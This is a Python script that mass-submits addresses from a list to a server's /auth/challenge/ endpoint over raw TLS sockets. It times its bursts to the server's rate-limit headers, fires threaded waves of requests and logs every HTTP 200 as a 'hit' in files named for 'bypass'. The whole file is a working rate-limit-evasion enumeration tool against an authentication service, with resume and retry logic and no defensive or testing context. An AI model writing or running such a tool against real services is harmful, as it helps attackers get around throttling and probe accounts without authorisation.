import socket,ssl,json,os,time,threading,collections
HOST="<HOST>"
CTX=ssl.create_default_context()
LIST=os.environ.get("LIST","/root/w86999/rest.txt")
PROG=os.environ.get("PROG","/root/w86999/bypass_prog.json")
HIT=os.environ.get("HIT","/root/w86999/bypass_hits.log")
START=int(os.environ.get("START","0"))
CAP=int(os.environ.get("CAP","650"))
WAVE=int(os.environ.get("WAVE","100"))
MAXSEC=int(os.environ.get("MAXSEC","7200"))
LABEL=os.environ.get("LABEL","jump")
def log(m):
    print("%s [%s] %s"%(time.strftime('%H:%M:%S'),LABEL,m),flush=True)
def raw(path,body,timeout=20):
    try:
        s=socket.create_connection((HOST,443),timeout=6)
        ss=CTX.wrap_socket(s,server_hostname=HOST); ss.settimeout(timeout)
    except Exception:
        return 0,None,None,b""
    b=body.encode()
    h="POST "+path+" HTTP/1.1\r\nHost: "+HOST+"\r\nConnection: close\r\nContent-Type: application/json\r\nContent-Length: %d\r\n\r\n"%len(b)
    try:
        ss.sendall(h.encode()+b); buf=b""
        while True:
            c=ss.recv(65536)
            if not c: break
            buf+=c
        ss.close()
    except Exception:
        return 0,None,None,b""
    head=buf.split(b"\r\n\r\n",1)[0].decode("latin1")
    pp=head.split("\r\n",1)[0].split()
    code=int(pp[1]) if len(pp)>1 else 0
    rem=reset=None
    for ln in head.split("\r\n")[1:]:
        k,_,v=ln.partition(":")
        k=k.strip().lower(); v=v.strip()
        if k=="x-ratelimit-remaining": rem=v
        elif k=="x-ratelimit-reset": reset=v
    return code,rem,reset,buf.split(b"\r\n\r\n",1)[1] if b"\r\n\r\n" in buf else b""
addrs=[l.strip() for l in open(LIST) if l.strip()]
if os.path.exists(PROG):
    p=json.load(open(PROG))
    p["idx"]=max(START,p["idx"]-CAP)
    log("resume %s"%p)
else:
    p={"idx":START,"done":0,"hit":0,"attempts":0,"cycles":0}
retry=collections.deque(p.pop("retry",[]))
probe=addrs[0] if addrs else ""
def save():
    p["retry"]=list(retry); p["ts"]=time.time()
    tmp=PROG+".tmp"
    with open(tmp,"w") as f: json.dump(p,f)
    os.replace(tmp,PROG)
t_begin=time.time()
log("start list=%s total=%d idx=%d done=%d hit=%d retry=%d"%(LIST,len(addrs),p["idx"],p["done"],p["hit"],len(retry)))
while time.time()-t_begin < MAXSEC:
    cyc=[]
    while retry and len(cyc)<CAP: cyc.append(retry.popleft())
    while p["idx"]<len(addrs) and len(cyc)<CAP:
        cyc.append(addrs[p["idx"]]); p["idx"]+=1
    if not cyc:
        log("queue empty -> DONE"); break
    fresh=False; t0=time.time(); last=""
    while time.time()-t0<95:
        c,rem,reset,b=raw("/auth/challenge/",'{"signer":"%s"}'%probe)
        last="c=%s rem=%s reset=%s"%(c,rem,reset)
        try:
            if c==401 and (int(rem)>=250 or int(reset)>=55):
                fresh=True; break
        except Exception: pass
        <REDACTED>
    if not fresh:
        log("no fresh window %s"%last); time.sleep(4); continue
    p["cycles"]+=1
    for w in range(0,len(cyc),WAVE):
        batch=cyc[w:w+WAVE]
        res=[]; lock=threading.Lock()
        def one(a):
            c,rem,reset,b=raw("/auth/challenge/",'{"signer":"%s"}'%a)
            with lock: res.append((a,c,b))
        ths=[threading.Thread(target=one,args=(a,)) for a in batch]
        for x in ths: x.start()
        for x in ths: x.join()
        n={}
        for a,c,b in res:
            p["attempts"]+=1; n[c]=n.get(c,0)+1
            if c==200:
                p["hit"]+=1
                with open(HIT,"a") as f: f.write(json.dumps({"addr":a,"body":b.decode("utf-8","replace"),"ts":time.time()})+"\n")
                log("HIT200 %s %s"%(a,b[:200]))
            elif c==401:
                p["done"]+=1
            else:
                retry.append(a)
        save()
        log("wave%d n=%s done=%d hit=%d retry=%d"%(w//WAVE,n,p["done"],p["hit"],len(retry)))
        if n.get(401,0)==0:
            for a in cyc[w+WAVE:]: retry.append(a)
            break
        time.sleep(0.35)
    save()
    log("cycle end cycles=%d done=%d hit=%d attempts=%d idx=%d retry=%d"%(p["cycles"],p["done"],p["hit"],p["attempts"],p["idx"],len(retry)))
log("EXIT idx=%d done=%d hit=%d attempts=%d"%(p["idx"],p["done"],p["hit"],p["attempts"]))
